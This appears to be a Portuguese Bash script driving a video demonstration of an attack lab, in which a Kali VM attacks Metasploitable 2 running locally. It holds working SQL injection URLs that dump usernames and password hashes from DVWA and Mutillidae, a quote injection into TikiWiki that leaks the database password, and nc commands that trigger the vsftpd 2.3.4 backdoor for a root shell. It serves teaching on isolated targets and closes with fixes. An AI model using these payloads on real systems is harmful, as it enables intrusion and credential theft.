#!/usr/bin/env bash
# Roteiro interativo do vídeo: cada Enter [N] na tela corresponde ao ⏎ N do video.md.
#   Enter = executar/abrir · p + Enter = pular · q + Enter = sair
set -uo pipefail
cd -- "$(dirname -- "$0")"
ABRIR="${ABRIR:-open}"   # ABRIR=echo para testar sem abrir o navegador
HOST="http://127.0.0.1:8081"

B=$'\e[1m'; D=$'\e[2m'; G=$'\e[32m'; C=$'\e[36m'; Y=$'\e[33m'; R=$'\e[0m'

# --- payloads dos 3 sites (URL já com o ataque) -----------------------------
DVWA="$HOST/dvwa/vulnerabilities/sqli/?id=1%27%20UNION%20SELECT%20user%2Cpassword%20FROM%20users--%20-&Submit=Submit"
MUTI="$HOST/mutillidae/index.php?page=user-info.php&username=%27%20UNION%20SELECT%201%2Cconcat(0x424547494e3a%2Cusername%2C0x3a%2Cpassword%2C0x3a454e44)%2C3%2C4%2C5%20FROM%20owasp10.accounts--%20-&password=x&user-info-php-submit-button=View+Account+Details"
TIKI="$HOST/tikiwiki/tiki-listpages.php?find=%27&search=find&sort_mode=1"

N=0
esperar() { # mostra o número do Enter e lê a tecla; retorna 1 se for para pular
  local r; N=$((N+1)); printf '%s' "${D}  ↵ [$N] $1${R}"; read -r r || r=""
  printf '\r\e[2K'
  [[ "$r" == q ]] && { echo "Saindo."; exit 0; }
  [[ "$r" == p ]] && return 1
  return 0
}

secao() {
  esperar "próxima tela: $1" || true
  clear
  echo "${B}${C}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${R}"
  echo "${B}${C}  $1${R}"
  echo "${B}${C}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${R}"
  echo
}

rodar() { # mostra o comando como se fosse digitado e executa após Enter
  echo "${B}${G}\$${R} ${B}$1${R}"
  esperar "executar" || { echo "${D}  (pulado)${R}"; echo; return; }
  bash -c "$1"
  echo
}

web() { # descricao URL
  echo "${B}${Y}🌐 $1${R}"
  esperar "abrir no navegador" || { echo "${D}  (pulado)${R}"; echo; return; }
  $ABRIR "$2"
  echo "${D}  aberto no navegador${R}"; echo
}

alvo_ok() { curl -s -m3 -o /dev/null -w '%{http_code}' "$HOST/dvwa/login.php" 2>/dev/null; }

# ---------------------------------------------------------------- preparação
clear
echo "${B}Roteiro interativo — SQL Injection (Kali + Metasploitable 2)${R}"
echo
if [[ "$ABRIR" == echo ]]; then
  echo "(modo teste: não liga o lab)"
else
# Kali
if [[ "$(limactl list kali --format '{{.Status}}' 2>/dev/null)" != Running ]]; then
  echo "Ligando a VM Kali (não grave esta parte)..."; limactl start kali >/dev/null 2>&1 || true
fi
# Metasploitable (QEMU)
if [[ "$(alvo_ok)" != 200 ]]; then
  if [[ -f metasploitable/metasploitable.qcow2 ]]; then
    echo "Subindo a Metasploitable no QEMU (boot emulado leva 1-3 min)..."
    bash scripts/iniciar_metasploitable.sh >/dev/null 2>&1 || true
    printf 'Aguardando os alvos HTTP'
    for _ in $(seq 1 60); do [[ "$(alvo_ok)" == 200 ]] && break; printf '.'; sleep 5; done
    echo
  else
    echo "${Y}Atenção:${R} a imagem metasploitable.qcow2 ainda não existe."
    echo "Prepare a VM antes de gravar:  bash scripts/preparar_metasploitable.sh"
    echo "(depois: bash scripts/iniciar_metasploitable.sh). Seguindo mesmo assim."
  fi
fi
[[ "$(alvo_ok)" == 200 ]] && echo "${G}Alvos no ar (HTTP 200).${R}" || echo "${Y}Alvos ainda não responderam — veja a mensagem acima.${R}"
# Mutillidae e TikiWiki vêm mal configurados de fábrica; ajusta uma vez (idempotente).
[[ "$(alvo_ok)" == 200 ]] && bash scripts/corrigir_sites_metasploitable.sh >/dev/null 2>&1 || true
fi
echo
echo "${B}Antes de gravar:${R} abra o login do DVWA, entre com ${B}admin / password${R}"
echo "e em DVWA Security escolha ${B}low${R}."
printf '%s' "${D}  (Enter abre o login do DVWA)${R}"; read -r _ || true; printf '\r\e[2K'
$ABRIR "$HOST/dvwa/login.php"
echo
echo "Comece a gravar e aperte Enter."

# ---------------------------------------------------------------- ⏎ 1
secao "1. O laboratório"
cat <<'DIAGRAMA'
   VM Kali (Lima)                 Host macOS (QEMU)
   192.168.5.15                   VM Metasploitable 2  →  3 sites vulneráveis
        │  ataca via rede              :8081 HTTP  (DVWA, Mutillidae, TikiWiki)
        └───────────────────────────► :2121 FTP   (vsftpd 2.3.4 — backdoor)
DIAGRAMA
echo

# ---------------------------------------------------------------- ⏎ 2–3
secao "2. Lab no ar"
rodar "limactl list | grep -E 'NAME|kali'; for s in dvwa/login.php mutillidae/index.php tikiwiki/tiki-listpages.php; do printf '%-30s HTTP %s\n' \"\$s\" \"\$(curl -s -m3 -o /dev/null -w '%{http_code}' $HOST/\$s)\"; done"

# ---------------------------------------------------------------- ⏎ 4–5
secao "3. Site 1 — DVWA (UNION-based)"
echo "Payload:  1' UNION SELECT user,password FROM users-- -"; echo
web "Abrir o DVWA já com o ataque (mostra os 5 usuários e hashes)" "$DVWA"

# ---------------------------------------------------------------- ⏎ 6–7
secao "4. Site 2 — Mutillidae (UNION-based)"
echo "Payload:  ' UNION SELECT 1,concat(...),3,4,5 FROM owasp10.accounts-- -"; echo
web "Abrir o Mutillidae já com o ataque (usuários e senhas do banco)" "$MUTI"

# ---------------------------------------------------------------- ⏎ 8–9
secao "5. Site 3 — TikiWiki (error-based)"
echo "Ataque:  uma aspa em 'find' quebra a query e o erro vaza a senha do banco"; echo
web "Abrir o TikiWiki com a aspa (role até ver usuário/senha do MySQL)" "$TIKI"

# ---------------------------------------------------------------- ⏎ 10–11
secao "6. Exploit — vsftpd 2.3.4 (shell de root)"
if limactl shell kali true 2>/dev/null; then
  rodar "limactl shell kali bash -s < scripts/executar_exploit_vsftpd.sh"
else
  echo "${D}(Kali indisponível — provando o backdoor direto pela porta 6200)${R}"
  rodar "printf 'USER x:)\\r\\nPASS y\\r\\n' | nc -w5 127.0.0.1 2121 >/dev/null 2>&1; sleep 1; printf 'id; hostname; uname -a; exit\\n' | nc -w8 127.0.0.1 6200"
fi

# ---------------------------------------------------------------- ⏎ 12–13
secao "7. Conclusão"
cat <<'FIM'
  3 sites com SQL Injection:  DVWA · Mutillidae · TikiWiki
  1 exploit:                  vsftpd 2.3.4  →  shell de root

  Causa: entrada concatenada no SQL e serviço desatualizado.
  Correção: prepared statements, menor privilégio, não exibir erros, atualizar.
FIM
echo
esperar "fim — Enter para sair" || true
echo "Evidências em ./evidencias/ · para desligar: bash scripts/parar_metasploitable.sh && limactl stop kali"
